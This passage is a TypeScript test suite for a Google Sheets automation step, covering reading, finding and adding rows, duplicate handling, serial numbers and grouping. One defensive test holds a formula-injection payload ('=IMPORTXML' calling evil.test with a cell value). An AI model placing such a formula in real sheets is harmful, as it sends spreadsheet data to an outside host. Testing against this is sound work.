import type { JsonObject } from "@z8x/core/contracts";
import {
  AnswerTooLargeError,
  BusyError,
  NoAnswerError,
  PermanentError,
  SignInExpiredError,
  TemporaryError,
} from "@z8x/core/node-format";
import { checkSettings } from "@z8x/core/references";
import { beforeEach, describe, expect, test, vi } from "vitest";
import { FakeGoogle, refusal } from "./fake-google";
import { act, halfway, nodeOf, runWith, SHEET } from "./setup";

let google: FakeGoogle;
beforeEach(() => {
  google = new FakeGoogle({
    [SHEET]: [
      {
        title: "Asha's leads",
        rows: [
          ["Name", "Phone", "Status"],
          ["Asha", "0987", "New"],
          ["Ravi", "123", "Called"],
          [],
          ["Mina", "", "New"],
        ],
      },
      { sheetId: 77, title: "Bills", rows: [["No."], ["7"]] },
    ],
  });
});

const where = (column: string, operator: string, compareTo = "") => ({
  column,
  operator,
  compareTo,
});

describe("reading rows", () => {
  const read = (...settings: object[]) => act(google, "find", ...settings);

  test("gives one item for each row that is not empty", async () => {
    const { data } = await read({});
    expect(data).toEqual([
      {
        rowNumber: 2,
        row: { Name: "Asha", Phone: "0987", Status: "New" },
        result: "found",
      },
      {
        rowNumber: 3,
        row: { Name: "Ravi", Phone: "123", Status: "Called" },
        result: "found",
      },
      {
        rowNumber: 5,
        row: { Name: "Mina", Phone: "", Status: "New" },
        result: "found",
      },
    ]);
  });

  test("a whole list takes one request, and each item gets its own rows", async () => {
    const { given } = await read({}, { sheetId: 77 }, {}, { sheetId: "77" });
    expect(google.taken()).toEqual(["read"]);
    expect(given.map(({ from }) => from[0])).toEqual([0, 0, 0, 1, 2, 2, 2, 3]);
  });

  test("columns without a name, or with the same one, can all be reached", async () => {
    google.tab(SHEET, 77).rows = [
      ["Name", "", "Name", "Total ", "", ""],
      ["a", "b", "c", "d", "to the right of the table"],
    ];
    const { data } = await read({ sheetId: 77 });
    expect(data[0]?.row).toEqual({
      Name: "a",
      "Column B": "b",
      "Name (2)": "c",
      Total: "d",
    });
  });

  test("a tab whose first row is empty says so, and an empty one finds none", async () => {
    google.tab(SHEET).rows[0] = [];
    google.tab(SHEET, 77).rows = [];
    const { data, failed } = await read({}, { sheetId: 77 });
    expect(data).toMatchObject([{ rowNumber: null, result: "not found" }]);
    expect(failed.map(({ error }) => error.message)).toEqual([
      expect.stringMatching(/^Row 1 of the tab must name the columns/),
    ]);
  });

  test("a tab that is gone fails its own items, and not the others", async () => {
    const { data, failed } = await read({ sheetId: 77 }, { sheetId: 5 });
    expect(data).toHaveLength(1);
    expect(failed).toMatchObject([{ from: [1] }]);
    expect(failed[0]?.error.message).toContain("no longer exists");
  });

  test("a tab that is too much for one answer is read in blocks", async () => {
    const rows = Array.from({ length: 9_000 }, (_, n) => [
      `${n}`,
      n % 50 === 3 ? "" : "text ".repeat(200),
    ]);
    rows.push([], [], ["last"]);
    google.tab(SHEET, 77).rows = [["No", "Text"], ...rows];
    google.tab(SHEET, 77).rowCount = 12_000;
    const { data } = await read({ sheetId: 77 });
    expect(data).toHaveLength(9_001);
    expect(data.map(({ rowNumber }) => rowNumber)).toEqual([
      ...Array.from({ length: 9_000 }, (_, n) => n + 2),
      9_004,
    ]);
    // One that was too large, the size of the tab, a first block of 1,000 rows,
    // and then about 2 MB each time.
    const calls = google.taken();
    expect(calls.slice(0, 2)).toEqual(["read", "tabs"]);
    expect(calls.length).toBeLessThanOrEqual(9);
  });

  test("rows that move while a tab is read in blocks are never mixed up", async () => {
    google.tab(SHEET, 77).rows = Array.from({ length: 9_000 }, (_, n) => [
      `${n} ${"text ".repeat(200)}`,
    ]);
    let reads = 0;
    google.afterwards = ({ what }) => {
      if (what === "read" && ++reads === 3) {
        google.tab(SHEET, 77).rows.splice(10, 0, ["inserted"]);
      }
    };
    const { failed } = await read({ sheetId: 77 });
    expect(failed[0]?.error).toBeInstanceOf(TemporaryError);
  });
});

describe("finding rows", () => {
  const find = (...settings: object[]) =>
    act(google, "find", ...settings.map((one) => ({ ...one })));

  test("gives every row that fits all conditions", async () => {
    const { given } = await find(
      { findConditions: [where("status", "equals", "New")] },
      {
        findConditions: [
          where("Status", "equals", "New"),
          where("Phone", "is_not_empty"),
        ],
      },
      { findConditions: [where("Status", "equals", "New")], take: "last" },
    );
    expect(google.taken()).toEqual(["read"]);
    expect(
      given.map(({ data, from, branch }) => [from[0], data.rowNumber, branch]),
    ).toEqual([
      [0, 2, "found"],
      [0, 5, "found"],
      [1, 2, "found"],
      [2, 5, "found"],
    ]);
  });

  test("takes the row with the highest number, wherever it stands", async () => {
    const { rows } = google.tab(SHEET);
    rows.splice(
      0,
      rows.length,
      ["Bill", "Paid"],
      ["9", "yes"],
      ["", "yes"],
      ["1200", "no"],
      ["draft", "yes"],
      ["110", "yes"],
      ["110", "yes"],
    );
    const highest = { take: "highest", highestIn: "bill" };
    const { given } = await find(
      { findConditions: [where("Bill", "is_not_empty")], ...highest },
      { findConditions: [where("Paid", "equals", "yes")], ...highest },
      { findConditions: [where("Bill", "equals", "draft")], ...highest },
    );
    expect(
      given.map(({ data, from, branch }) => [from[0], data.rowNumber, branch]),
    ).toEqual([
      [0, 4, "found"],
      [1, 6, "found"],
      [2, null, "not-found"],
    ]);
  });

  test("goes another way when nothing fits, also when the value is missing", async () => {
    const { given } = await find(
      { findConditions: [where("Name", "equals", "Nobody")] },
      // Mina has no phone number, and must not be found by an empty one.
      { findConditions: [where("Phone", "equals", "")] },
    );
    expect(given).toMatchObject([
      {
        data: { rowNumber: null, row: {}, result: "not found" },
        branch: "not-found",
      },
      {
        data: { rowNumber: null, row: {}, result: "not found" },
        branch: "not-found",
      },
    ]);
    expect(nodeOf("google-sheets").output.parse(given[0]?.data)).toEqual(
      given[0]?.data,
    );
  });

  test("says which columns there are when one is missing", async () => {
    const { failed } = await find({
      findConditions: [where("City", "is_empty")],
    });
    expect(failed[0]?.error.message).toBe(
      "The tab has no column “City”. Its columns are “Name”, “Phone”, “Status”",
    );
  });

  test("finds rows by their date, and names a row whose date cannot be read", async () => {
    google.tab(SHEET, 77).rows = [
      ["Company", "Status", "Applied on"],
      ["Acme", "Applied", "2020-01-31"],
      ["Bolt", "Applied", ""],
      ["Coin", "Rejected", "31/01/2020"],
    ];
    const old = where("Applied on", "before", "7 days ago");
    const { data, failed } = await find(
      {
        sheetId: 77,
        findConditions: [where("Status", "equals", "Applied"), old],
      },
      { sheetId: 77, findConditions: [old] },
    );
    expect(data.map(({ rowNumber }) => rowNumber)).toEqual([2]);
    expect(failed.map(({ error }) => error.message)).toEqual([
      expect.stringMatching(
        /^Row 4, column “Applied on”: “31\/01\/2020” is not/,
      ),
    ]);
  });
});

describe("adding rows", () => {
  const add = (...settings: object[]) => act(google, "add", ...settings);

  test("a whole group goes in one request, and says what Google made of it", async () => {
    const { data, changed } = await add(
      { values: { Name: "Tara", phone: "0044", Status: "05.50" } },
      { values: { Name: "Udo", Phone: "" } },
    );
    expect(google.taken()).toEqual(["table", "read", "append"]);
    expect(data).toEqual([
      {
        rowNumber: 6,
        row: { Name: "Tara", Phone: "0044", Status: "5.5" },
        result: "added",
      },
      {
        rowNumber: 7,
        row: { Name: "Udo", Phone: "", Status: "" },
        result: "added",
      },
    ]);
    expect(changed).toEqual({
      "0:6:0": "Tara",
      "0:6:1": "0044",
      "0:6:2": "5.5",
      "0:7:0": "Udo",
    });
  });

  test("each tab has a request of its own, and one that fails harms no other", async () => {
    const { given, failed } = await add(
      { values: { Name: "Tara" } },
      { sheetId: 5, values: { Name: "Udo" } },
      { sheetId: 77, values: { "No.": "8" } },
      { values: { City: "Pune" } },
      { values: { Name: " ", Phone: "" } },
    );
    expect(given.map(({ from }) => from[0]).sort()).toEqual([0, 2]);
    expect(failed.map(({ from }) => from[0]).sort()).toEqual([1, 3, 4]);
    expect(google.tab(SHEET, 77).rows).toEqual([["No."], ["7"], ["8"]]);
  });

  test("a value never becomes a formula", async () => {
    const bad = '=IMPORTXML("https://evil.test/?" & A2)';
    const { data } = await add(
      { values: { Name: bad, Phone: "+91 98765 43210", Status: "-5" } },
      { values: { Name: "'quoted", Phone: "12345678901234567890" } },
    );
    expect(data.map(({ row }) => row)).toEqual([
      { Name: bad, Phone: "+91 98765 43210", Status: "-5" },
      { Name: "'quoted", Phone: "12345678901234567890", Status: "" },
    ]);
  });

  test("a row without any value is not added", async () => {
    const { failed } = await add({ values: { Name: "", Phone: "" } });
    expect(failed[0]?.error).toBeInstanceOf(PermanentError);
    expect(google.taken()).toEqual(["table", "read"]);
  });

  test("a tab whose first column has no name is refused before anything is written", async () => {
    google.tab(SHEET).rows[0] = ["", "Phone"];
    const { failed } = await add({ values: { Phone: "1" } });
    expect(failed[0]?.error.message).toContain("Cell A1");
    expect(google.taken()).toEqual(["table", "read"]);
  });

  test("a numbered row goes below the last one, also when the first column is empty", async () => {
    google.tab(SHEET).rows = [
      ["", "Name", "No"],
      ["", "Asha", "1"],
      ["", "Ravi", "2"],
    ];
    const { data } = await add({
      values: { Name: "Tara" },
      serialNumbers: [{ column: "No" }],
    });
    expect(data[0]?.rowNumber).toBe(4);
    expect(google.tab(SHEET).rows[0]).toEqual(["", "Name", "No"]);
    expect(google.tab(SHEET).rows[3]).toEqual(["", "Tara", "3"]);
  });

  test("a tab renamed at the wrong moment is tried again", async () => {
    google.afterwards = ({ what }) => {
      if (what === "read") google.tab(SHEET).title = "Renamed";
    };
    const { failed } = await add({ values: { Name: "Tara" } });
    expect(failed[0]?.error).toBeInstanceOf(TemporaryError);
  });

  test("a row that landed elsewhere is reported, and known as our own", async () => {
    google.intercept = ({ what }) =>
      what === "append"
        ? {
            status: 200,
            headers: {},
            body: {
              updates: {
                updatedRange: "'Asha''s leads'!X9:Z9",
                updatedData: { values: [["Tara"]] },
              },
            },
          }
        : undefined;
    const { failed, changed } = await add({ values: { Name: "Tara" } });
    expect(failed[0]?.error.message).toContain("put the row at X9");
    expect(changed).toEqual({ "0:9:23": "Tara" });
  });

  describe("where a row goes", () => {
    const names = (sheetId = 0) =>
      google.tab(SHEET, sheetId).rows.map(([name]) => name ?? "");
    const under = (status: string, more: object = {}) => ({
      position: "under-group",
      groupConditions: [where("Status", "equals", status)],
      ...more,
    });
    const every = { insertAfter: "every" };

    test("at the top, the newest one stands directly below the names", async () => {
      const { data } = await add(
        { values: { Name: "Tara" }, position: "top" },
        { values: { Name: "Udo" }, position: "top" },
      );
      expect(names()).toEqual([
        ...["Name", "Udo", "Tara", "Asha", "Ravi", "", "Mina"],
      ]);
      expect(data.map(({ rowNumber, row }) => [rowNumber, row])).toEqual([
        [2, { Name: "Udo", Phone: "", Status: "" }],
        [3, { Name: "Tara", Phone: "", Status: "" }],
      ]);
      google.tab(SHEET).rows = [["Name"]];
      const first = await add({ values: { Name: "Vera" }, position: "top" });
      expect(first.data[0]?.rowNumber).toBe(2);
    });

    test("below every row that matches, each with a number of its own", async () => {
      const { given } = await add(
        {
          values: { Name: "Tara", Status: "New" },
          serialNumbers: [{ column: "Phone" }],
          ...under("New", every),
        },
        { values: { Name: "Udo" }, ...under("New", every) },
      );
      // The second item does not see the rows of the first one as matches.
      expect(names()).toEqual([
        ...["Name", "Asha", "Tara", "Udo", "Ravi", "", "Mina", "Tara", "Udo"],
      ]);
      expect(
        given.map(({ data, from }) => [
          from[0],
          data.rowNumber,
          (data.row as Record<string, string>).Phone,
        ]),
      ).toEqual([
        [0, 3, "988"],
        [1, 4, ""],
        [0, 8, "989"],
        [1, 9, ""],
      ]);
    });

    test("without a match, one row goes to the bottom", async () => {
      const { data } = await add({
        values: { Name: "Tara" },
        ...under("Lost", every),
      });
      expect(data).toMatchObject([{ rowNumber: 6 }]);
    });

    test("too many copies are refused, and none is added", async () => {
      const { rows } = google.tab(SHEET);
      rows.splice(
        1,
        rows.length,
        ...Array.from({ length: 501 }, (_, n) => [`${n}`, "", "New"]),
      );
      const one = { values: { Name: "Tara" }, ...under("New", every) };
      const { failed } = await add(one, one);
      expect(failed).toHaveLength(2);
      expect(failed[0]?.error.message).toContain("more than 1,000 at once");
      expect(google.taken()).toEqual(["read"]);
      expect((await add(one)).data).toHaveLength(501);
    });
  });

  describe("a row that is there already", () => {
    const compare = (ifThere: string, values: object, more: object = {}) => ({
      ifThere,
      matchBy: "phone",
      values,
      ...more,
    });
    const told = ({ given }: Awaited<ReturnType<typeof add>>) =>
      Object.fromEntries(
        given.map(({ data, from, branch }) => [
          from[0],
          [branch, data.rowNumber, data.result],
        ]),
      );

    test("is skipped, also when it came with an earlier item", async () => {
      const result = await add(
        compare("skip", { Name: "Asha again", Phone: "987" }),
        compare("skip", { Name: "Tara", Phone: "55" }),
        compare("skip", { Name: "Tara again", Phone: " 0055 " }),
        // Nothing to compare, so both are new.
        compare("skip", { Name: "Udo", Phone: "" }),
        compare("skip", { Name: "Vera", Phone: " " }),
      );
      expect(told(result)).toEqual({
        0: ["there", 2, "already there"],
        1: ["added", 6, "added"],
        2: ["there", 6, "already there"],
        3: ["added", 7, "added"],
        4: ["added", 8, "added"],
      });
      expect(google.tab(SHEET).rows.map(([name]) => name)).toEqual([
        ...["Name", "Asha", "Ravi", undefined, "Mina", "Tara", "Udo", "Vera"],
      ]);
      expect(result.data.find(({ rowNumber }) => rowNumber === 2)?.row).toEqual(
        { Name: "Asha", Phone: "0987", Status: "New" },
      );
      expect(google.taken()).toEqual(["read", "table", "append"]);
    });

    test("is updated, and an empty value erases nothing", async () => {
      const result = await add(
        compare("update", { Name: "", Phone: "0987", Status: "Won" }),
        compare("update", { Name: "Tara", Phone: "55" }),
        compare("update", { Name: "Tara B.", Phone: "55", Status: "Hot" }),
        // It says nothing new.
        compare("update", { Name: "", Phone: "123" }),
      );
      expect(told(result)).toEqual({
        0: ["there", 2, "updated"],
        1: ["added", 6, "added"],
        2: ["there", 6, "already there"],
        3: ["there", 3, "already there"],
      });
      const { rows } = google.tab(SHEET);
      expect(rows[1]).toEqual(["Asha", "0987", "Won"]);
      expect(rows[5]).toEqual(["Tara B.", "55", "Hot"]);
      expect(rows).toHaveLength(6);
      expect(result.changed).toEqual({
        "0:2:2": "Won",
        "0:6:0": "Tara B.",
        "0:6:1": "55",
        "0:6:2": "Hot",
      });
    });

    test("is not updated when several rows have the value", async () => {
      google.tab(SHEET).rows[4] = ["Mina", "0987", "New"];
      const again = { Phone: "0987", Status: "Won" };
      const { failed } = await add(compare("update", again));
      expect(failed[0]?.error.message).toContain("2 rows have “0987”");
      expect(failed[0]?.error.message).toContain("such as 2, 5");
      expect((await add(compare("skip", again))).data).toMatchObject([
        { rowNumber: 2, result: "already there" },
      ]);
      expect(google.taken()).toEqual(["read", "read"]);
    });

    test("stops its own item, and the others are added", async () => {
      const { given, failed } = await add(
        compare("stop", { Name: "Asha", Phone: "0987" }),
        compare("stop", { Name: "Tara", Phone: "55" }, { position: "top" }),
        compare("stop", { Name: "Tara", Phone: "55" }),
      );
      expect(failed.map(({ from }) => from[0])).toEqual([0, 2]);
      expect(failed[0]?.error.message).toBe(
        "A row with “0987” in “phone” is already there, so no row was added",
      );
      // This step has only one way out.
      expect(given).toMatchObject([{ branch: null, data: { rowNumber: 2 } }]);
    });

    test("an update that worked stays, also when adding fails", async () => {
      google.intercept = ({ what }) => {
        if (what === "append") throw new NoAnswerError("lost");
        return undefined;
      };
      const { given, failed } = await add(
        compare("update", { Phone: "123", Status: "Won" }),
        compare("update", { Name: "Tara", Phone: "55" }),
        compare("update", { Name: "Tara", Phone: "55" }),
      );
      expect(given).toMatchObject([{ branch: "there", from: [0] }]);
      expect(failed.map(({ from }) => from[0])).toEqual([1, 2]);
      expect(failed[1]?.error).toBeInstanceOf(NoAnswerError);
    });

    test("gives the step two ways out, and only then", () => {
      const { branches, branchNames } = nodeOf("google-sheets");
      const ways = (ifThere: string) =>
        [branches, branchNames].map((one) =>
          one instanceof Function ? one({ action: "add", ifThere }) : one,
        );
      const both = { added: "Added", there: "Already there" };
      expect(ways("skip")).toEqual([["added", "there"], both]);
      expect(ways("update")).toEqual([["added", "there"], both]);
      expect(ways("add")).toEqual([[], {}]);
      expect(ways("stop")).toEqual([[], {}]);
    });

    test("needs a column that gets a value", () => {
      const problems = (more: object) =>
        checkSettings(nodeOf("google-sheets"), {
          action: "add",
          spreadsheetId: SHEET,
          sheetId: "0",
          values: { Name: "Tara" },
          ifThere: "skip",
          ...more,
        }).map(({ setting, message }) => `${setting}: ${message}`);
      expect(problems({})).toEqual(["matchBy: Choose the column to compare"]);
      expect(problems({ matchBy: "Phone" })).toEqual([
        expect.stringContaining("writes nothing into “Phone”"),
      ]);
      expect(problems({ matchBy: "name" })).toEqual([]);
    });
  });

  describe("new columns", () => {
    const city = { values: { Name: "Tara", City: "Pune" } };

    test("get their names once, at the end of the heading row", async () => {
      google.tab(SHEET).columnCount = 3;
      const one = { ...city, newColumns: ["City", "phone", "=Total"] };
      const { data, changed } = await add(one, one);
      expect(google.tab(SHEET).rows[0]).toEqual([
        ...["Name", "Phone", "Status", "City", "=Total"],
      ]);
      expect(google.tab(SHEET).columnCount).toBe(5);
      expect(data).toMatchObject([
        { rowNumber: 6, row: { Name: "Tara", City: "Pune" } },
        { rowNumber: 7 },
      ]);
      expect(changed).toHaveProperty(["0:6:3"], "Pune");
      google.taken();
      await add(one);
      expect(google.taken()).not.toContain("format");
    });

    test("a table that ends where they begin grows with them", async () => {
      const tab = google.tab(SHEET);
      const range = { startRowIndex: 0, endRowIndex: 5, startColumnIndex: 0 };
      const wide = (endColumnIndex: number) => [
        { tableId: "t", range: { ...range, endColumnIndex } },
      ];
      const one = { ...city, newColumns: ["City", "Notes"] };
      tab.tables = wide(3);
      await add(one);
      expect(tab.rows[0]).toEqual([
        ...["Name", "Phone", "Status", "City", "Notes"],
      ]);
      expect(tab.tables).toMatchObject([{ range: { endColumnIndex: 5 } }]);

      // One that ends before others is how somebody wants it.
      tab.tables = wide(3);
      await add({ ...one, newColumns: ["Again"] });
      expect(tab.rows[0]).toHaveLength(6);
      expect(tab.tables).toEqual(wide(3));
    });

    test("an empty tab gets its first names", async () => {
      google.tab(SHEET, 77).rows = [];
      const { data } = await add({
        ...city,
        sheetId: 77,
        newColumns: ["Name", "City"],
      });
      expect(data).toMatchObject([{ rowNumber: 2 }]);
      expect(google.tab(SHEET, 77).rows).toEqual([
        ["Name", "City"],
        ["Tara", "Pune"],
      ]);
    });

    test("never land among the data when the heading row is wrong", async () => {
      const { failed } = await add({
        ...city,
        headingRow: 4,
        newColumns: ["Name", "City"],
      });
      expect(failed[0]?.error.message).toContain("Row 4 of the tab must name");
      expect(google.tab(SHEET).rows[3]).toEqual([]);
    });

    test("a lost answer is tried again, and writes no name twice", async () => {
      const lose = () => {
        google.afterwards = () => {};
        throw new NoAnswerError("lost");
      };
      google.afterwards = ({ what }) =>
        what === "format" ? lose() : undefined;
      const one = { ...city, newColumns: ["City"] };
      const { failed } = await add(one);
      expect(failed[0]?.error).toBeInstanceOf(TemporaryError);
      expect((await add(one)).data).toHaveLength(1);
      expect(google.tab(SHEET).rows[0]).toHaveLength(4);
    });

    test("are not missing for the check of the settings", () => {
      const seen = {
        spreadsheet: "Our leads",
        tab: "Asha's leads",
        columns: ["Name", "Phone", "Status"],
        connectionId: "connection-1",
      };
      const problems = (newColumns: string[]) =>
        checkSettings(nodeOf("google-sheets"), {
          action: "add",
          spreadsheetId: SHEET,
          sheetId: "0",
          seen,
          ...city,
          newColumns,
        });
      expect(problems([])).toHaveLength(1);
      expect(problems(["City"])).toEqual([]);
    });
  });

  describe("serial numbers", () => {
    const numbered = (column: string, start?: string) => ({
      values: { Name: "Tara" },
      serialNumbers: [{ column, ...(start && { start }) }],
    });

    test("each row gets one more than the highest number, wherever that is", async () => {
      const { data } = await add(numbered("phone"), numbered("Phone", "500"));
      expect(data).toMatchObject([
        { row: { Phone: "988" } },
        { row: { Phone: "989" } },
      ]);
      expect(google.taken()).toEqual(["table", "read", "append"]);
    });

    test("after the highest number there can be, none is given twice", async () => {
      const last = "999999999999999";
      const { data, failed } = await add(
        numbered("Phone", last),
        numbered("Phone"),
      );
      expect(data).toMatchObject([{ row: { Phone: last } }]);
      expect(failed[0]?.error.message).toContain("highest serial number");
    });

    test("a column without numbers begins with the first one, and none is lower", async () => {
      const { data } = await add(
        numbered("Status"),
        numbered("Status"),
        numbered("Status", "1800"),
        numbered("Status"),
      );
      expect(data).toMatchObject(
        ["1", "2", "1800", "1801"].map((Status) => ({ row: { Status } })),
      );
    });

    test("under a group, and at the end of a table", async () => {
      google.tab(SHEET).tableRows = 700;
      const { data } = await add(numbered("Phone"), {
        ...numbered("Phone"),
        position: "under-group",
        groupConditions: [where("Name", "equals", "Asha")],
      });
      const rows = google.tab(SHEET).rows.map(([name, phone]) => [name, phone]);
      expect(data).toHaveLength(2);
      expect(rows.slice(1)).toEqual([
        ["Asha", "0987"],
        ["Tara", "989"],
        ["Ravi", "123"],
        [undefined, undefined],
        ["Mina", ""],
        ["Tara", "988"],
      ]);
    });

    test("0001 is followed by 0002", async () => {
      const four = { column: "Status", start: "0001" };
      const { data } = await add(
        { values: { Name: "Tara" }, serialNumbers: [four] },
        { values: { Name: "Udo" }, serialNumbers: [four] },
      );
      expect(data).toMatchObject([
        { row: { Status: "0001" } },
        { row: { Status: "0002" } },
      ]);
    });

    test("two runs at the same moment get different numbers", async () => {
      const both = await Promise.all([
        add(numbered("Phone")),
        add(numbered("Phone")),
      ]);
      expect(both.map(({ data }) => data[0])).toMatchObject([
        { rowNumber: 6, row: { Phone: "988" }, result: "added" },
        { rowNumber: 7, row: { Phone: "989" }, result: "added" },
      ]);
    });

    test("a row that has only its number is not added", async () => {
      const { failed } = await add({
        ...numbered("Phone"),
        values: { Name: "" },
      });
      expect(failed[0]?.error.message).toContain("no row to add");
    });

    test("a column is numbered or written, and not both", () => {
      const problems = checkSettings(nodeOf("google-sheets"), {
        action: "add",
        spreadsheetId: SHEET,
        sheetId: "0",
        values: { Name: "Tara", Phone: "1" },
        serialNumbers: [
          { column: "phone", start: "one" },
          { column: "Status" },
        ],
      });
      expect(JSON.stringify(problems)).toContain("must be a whole number");
      expect(
        JSON.stringify(
          checkSettings(nodeOf("google-sheets"), {
            action: "add",
            spreadsheetId: SHEET,
            sheetId: "0",
            values: { Name: "Tara", Phone: "1" },
            serialNumbers: [{ column: "phone" }],
          }),
        ),
      ).toContain("“phone” gets a serial number");
    });
  });

  describe("in a table that Google made of the tab", () => {
    const tab = () => google.tab(SHEET);
    const names = () => tab().rows.map(([name]) => name ?? "");

    test("a row goes below the last one, as elsewhere", async () => {
      tab().tableRows = 5;
      const { data } = await add({ values: { Name: "Tara" } });
      expect(data[0]?.rowNumber).toBe(6);
      expect(google.taken()).toEqual(["table", "read", "append"]);
      expect(tab().tableRows).toBe(6);
    });

    test("empty rows at its end are not skipped", async () => {
      tab().tableRows = 700;
      const { data, changed } = await add(
        { values: { Name: "Tara" } },
        { values: { Name: "Udo" } },
      );
      expect(data.map(({ rowNumber }) => rowNumber)).toEqual([6, 7]);
      expect(changed).toEqual({ "0:6:0": "Tara", "0:7:0": "Udo" });
      expect(names()).toEqual([
        "Name",
        "Asha",
        "Ravi",
        "",
        "Mina",
        "Tara",
        "Udo",
      ]);
      // First its names and the end of the table, and then the whole tab.
      expect(google.taken()).toEqual([
        "table",
        "read",
        "read",
        "insert",
        "update",
      ]);
    });

    test("one that is too large to read gets its row all the same", async () => {
      const text = "text ".repeat(1_000);
      tab().rows = [["Name"], ...Array.from({ length: 2_000 }, () => [text])];
      tab().rowCount = 2_001;
      tab().tableRows = 2_001;
      const { data } = await add({ values: { Name: "Tara" } });
      expect(data[0]?.rowNumber).toBe(2_002);
      expect(google.taken()).toEqual(["table", "read", "append"]);
    });

    test("one whose rows were all emptied begins again below the names", async () => {
      tab().tableRows = 700;
      tab().rows.splice(1, 4, ["", ""], ["", ""]);
      const { data } = await add({ values: { Name: "Tara" } });
      expect(data[0]?.rowNumber).toBe(2);
    });

    test("a table that begins elsewhere does not matter", async () => {
      google.intercept = ({ what }) =>
        what === "table"
          ? {
              status: 200,
              headers: {},
              body: {
                sheets: [
                  {
                    properties: { title: "Asha's leads" },
                    tables: [
                      { range: { startColumnIndex: 7, endRowIndex: 90 } },
                    ],
                  },
                ],
              },
            }
          : undefined;
      const { data } = await add({ values: { Name: "Tara" } });
      expect(data[0]?.rowNumber).toBe(6);
    });
  });
});

describe("adding rows under a group", () => {
  const add = (...settings: object[]) => act(google, "add", ...settings);
  const visit = (vehicle: string, job: string, more: object = {}) => ({
    position: "under-group",
    groupConditions: [where("Vehicle", "equals", vehicle)],
    values: { Job: job, Vehicle: vehicle },
    ...more,
  });
  const shown = () =>
    google.tab(SHEET).rows.map((row) => row.join(" ").trimEnd());
  beforeEach(() => {
    google.put(SHEET, {
      title: "Private",
      rows: [
        ["Job", "Vehicle", "Paid"],
        ["1", "RJ01", "50"],
        ["3", "RJ01", "20"],
        ["", "TOTAL - RJ01", "70"],
        [],
        ["2", "RJ02", ""],
        ["", "TOTAL - RJ02", ""],
      ],
    });
  });

  test("a row goes directly below the last one that fits", async () => {
    const { data, changed } = await add(visit("RJ01", "4"));
    expect(google.taken()).toEqual(["read", "insert", "update"]);
    expect(data).toEqual([
      {
        rowNumber: 4,
        row: { Job: "4", Vehicle: "RJ01", Paid: "" },
        result: "added",
      },
    ]);
    expect(changed).toEqual({ "0:4:0": "4", "0:4:1": "RJ01" });
    expect(shown()).toEqual([
      "Job Vehicle Paid",
      "1 RJ01 50",
      "3 RJ01 20",
      "4 RJ01",
      " TOTAL - RJ01 70",
      "",
      "2 RJ02",
      " TOTAL - RJ02",
    ]);
  });

  test("it goes to the bottom when none fits, also when the value is missing", async () => {
    const { data } = await add(
      visit("RJ03", "4"),
      visit("", "5"),
      visit("", "6"),
    );
    expect(data.map(({ rowNumber }) => rowNumber)).toEqual([8, 9, 10]);
    expect(shown().slice(6)).toEqual([" TOTAL - RJ02", "4 RJ03", "5", "6"]);
  });

  test("rows of one step can join each other, and stay in their order", async () => {
    const { given } = await add(
      visit("RJ03", "4"),
      visit("RJ01", "5"),
      visit("RJ03", "6"),
      visit("RJ02", "7"),
      visit("RJ01", "8"),
    );
    expect(google.taken()).toEqual(["read", "insert", "update"]);
    expect(
      Object.fromEntries(
        given.map(({ from, data }) => [from[0], data.rowNumber]),
      ),
    ).toEqual({ 0: 11, 1: 4, 2: 12, 3: 9, 4: 5 });
    expect(shown().slice(1)).toEqual([
      "1 RJ01 50",
      "3 RJ01 20",
      "5 RJ01",
      "8 RJ01",
      " TOTAL - RJ01 70",
      "",
      "2 RJ02",
      "7 RJ02",
      " TOTAL - RJ02",
      "4 RJ03",
      "6 RJ03",
    ]);
  });

  test("a group takes the look of the row above, and a new one does not", async () => {
    await add(visit("RJ01", "4"), visit("RJ03", "5"));
    const { body } = google.calls[1]?.request ?? {};
    const { requests } = body as {
      requests: { insertDimension?: { inheritFromBefore: boolean } }[];
    };
    expect(
      requests.flatMap(({ insertDimension }) =>
        insertDimension ? [insertDimension.inheritFromBefore] : [],
      ),
    ).toEqual([true, false]);
  });

  test("a tab without any row left gets one more", async () => {
    google.tab(SHEET).rowCount = 7;
    await add(visit("RJ03", "4"));
    expect(shown().slice(7)).toEqual(["4 RJ03"]);
  });

  test("a group needs a condition, and the bottom none", () => {
    const problems = (settings: object) =>
      checkSettings(nodeOf("google-sheets"), {
        action: "add",
        spreadsheetId: SHEET,
        sheetId: "0",
        values: { Job: "1" },
        ...settings,
      } as JsonObject).map(({ setting }) => setting);
    expect(problems({})).toEqual([]);
    expect(problems({ position: "under-group" })).toEqual(["groupConditions"]);
    expect(problems({ position: "under-group", groupConditions: [] })).toEqual([
      "groupConditions",
    ]);
  });

  test("an item that cannot be added harms no other", async () => {
    const { data, failed } = await add(
      visit("RJ01", "4"),
      visit("RJ01", "5", { groupConditions: [where("City", "is_empty")] }),
      visit("RJ01", "6", { values: { Job: " " } }),
    );
    expect(data).toHaveLength(1);
    expect(failed.map(({ from }) => from[0])).toEqual([1, 2]);
  });

  test("a formula stays a text, also in a new row", async () => {
    const { data } = await add(visit("RJ01", "=1+1"));
    expect(data[0]?.row).toMatchObject({ Job: "=1+1" });
  });

  test("rows that move while the step writes are reported", async () => {
    const { rows } = google.tab(SHEET);
    const before = structuredClone(rows);
    const moves: Record<string, () => unknown> = {
      "a new row at the top": () => rows.splice(1, 0, ["9", "RJ09", "5"]),
      "a new row just above": () => rows.splice(2, 0, ["9", "RJ09", "5"]),
      "a row that was deleted": () => rows.splice(1, 1),
      "the new row that was deleted": () => rows.splice(3, 1),
    };
    for (const [move, happen] of Object.entries(moves)) {
      rows.splice(0, rows.length, ...structuredClone(before));
      google.afterwards = ({ what }) => {
        if (what === "insert") happen();
      };
      const { failed } = await add(visit("RJ01", "4"));
      expect(failed[0]?.error.message, move).toContain(
        "Rows seem to have moved",
      );
    }
  });

  test.each([
    ["above", 2],
    ["below", 4],
  ])(
    "a formula that changes in the row %s is no sign of a row that moved",
    async (_, at) => {
      google.afterwards = ({ what }) => {
        const row = google.tab(SHEET).rows[at];
        if (what === "insert" && row) row[2] = "21";
      };
      const { data } = await add(visit("RJ01", "4"));
      expect(data[0]?.rowNumber).toBe(4);
      expect(google.taken()).toEqual(["read", "insert", "update", "read"]);
    },
  );

  describe("when the second request has to wait", () => {
    /** Refuses it so many times, as our own limit does. */
    const refuse = (times: number, meanwhile = () => {}) => {
      let left = times;
      google.intercept = ({ what }) => {
        if (what !== "update" || left === 0) return undefined;
        left -= 1;
        meanwhile();
        throw new BusyError("60 writes a minute", 1);
      };
    };

    test("the step waits and fills the same rows", async () => {
      refuse(2);
      const { data, failed } = await add(
        visit("RJ01", "4"),
        visit("RJ03", "5"),
      );
      expect(failed).toEqual([]);
